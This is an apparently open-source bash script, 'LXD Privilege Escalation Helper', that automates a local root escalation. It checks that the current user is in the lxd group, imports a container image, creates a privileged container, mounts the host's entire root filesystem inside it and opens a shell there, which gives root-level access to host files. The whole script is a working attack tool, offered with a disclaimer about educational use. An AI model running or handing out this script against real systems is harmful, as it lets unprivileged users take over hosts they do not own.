#!/bin/bash

# LXD Privilege Escalation Helper
#
# Author: M4rc0
# GitHub: https://github.com/M4rc0HR
#
# Description:
#   Automates privilege escalation via LXD by creating a
#   privileged container and mounting the host filesystem.
#
# Requirements:
#   - User must belong to the 'lxd' group
#   - LXD/LXC installed and initialized
#   - Snap-based LXD requires HOME under /home
#
# Usage:
#   ./lxd-privesc.sh -i <image.tar.gz>
#
# Disclaimer:
#   This script is provided for educational and authorized
#   security testing purposes only. The author is not
#   responsible for any misuse or damage caused.
#
# License:
#   MIT License



# Colors
RED="\e[31m"
GREEN="\e[32m"
YELLOW="\e[33m"
BLUE="\e[34m"
RESET="\e[0m"

IMAGE_FILE=""
IMAGE_ALIAS="alpine-image"
CONTAINER_NAME="pwn"

usage() {
    echo -e "${BLUE}LXD Privilege Escalation${RESET}"
    echo
    echo -e "${YELLOW}Usage:${RESET}"
    echo "  $0 -i <image.tar.gz>"
    echo
    echo -e "${YELLOW}Options:${RESET}"
    echo "  -i, --image     LXC image file (tar.gz)"
    echo "  -h, --help      Show this help message"
    echo
}

parse_args() {
    while [[ $# -gt 0 ]]; do
        case "$1" in
            -i|--image)
                IMAGE_FILE="$2"
                shift 2
                ;;
            -h|--help)
                usage
                exit 0
                ;;
            *)
                echo -e "${RED}[!] Unknown option: $1${RESET}"
                usage
                exit 1
                ;;
        esac
    done
}

validate_args() {
    if [[ -z "$IMAGE_FILE" ]]; then
        echo -e "${RED}[!] You must specify an image using -i${RESET}"
        usage
        exit 1
    fi

    if [[ ! -f "$IMAGE_FILE" ]]; then
        echo -e "${RED}[!] The file '$IMAGE_FILE' does not exist${RESET}"
        exit 1
    fi
}

check_lxd_group() {
    echo -e "${BLUE}[*] Checking lxd group membership...${RESET}"

    if ! getent group lxd > /dev/null; then
        echo -e "${RED}[!] The lxd group does not exist on this system${RESET}"
        exit 1
    fi

    if ! id -nG "$(whoami)" | grep -qw lxd; then
        echo -e "${RED}[-] Current user is NOT in the lxd group${RESET}"
        exit 1
    fi

    echo -e "${GREEN}[+] User belongs to the lxd group${RESET}"
}

run_lxd() {
    echo -e "${BLUE}[*] Importing image...${RESET}"
    lxc image list | grep -qw "$IMAGE_ALIAS" || \
        lxc image import "$IMAGE_FILE" --alias "$IMAGE_ALIAS" >/dev/null

    echo -e "${BLUE}[*] Creating privileged container...${RESET}"
    lxc list | grep -qw "$CONTAINER_NAME" || \
        lxc init "$IMAGE_ALIAS" "$CONTAINER_NAME" -c security.privileged=true >/dev/null

    echo -e "${BLUE}[*] Mounting host filesystem...${RESET}"
    lxc config device add "$CONTAINER_NAME" host-root disk \
        source=/ path=/mnt/root recursive=true >/dev/null

    echo -e "${BLUE}[*] Starting container...${RESET}"
    lxc start "$CONTAINER_NAME" 2>/dev/null

    echo -e "${GREEN}[+] Entering container shell${RESET}"
    lxc exec "$CONTAINER_NAME" /bin/sh
}

main() {
    parse_args "$@"
    validate_args
    check_lxd_group
    run_lxd
}

main "$@"
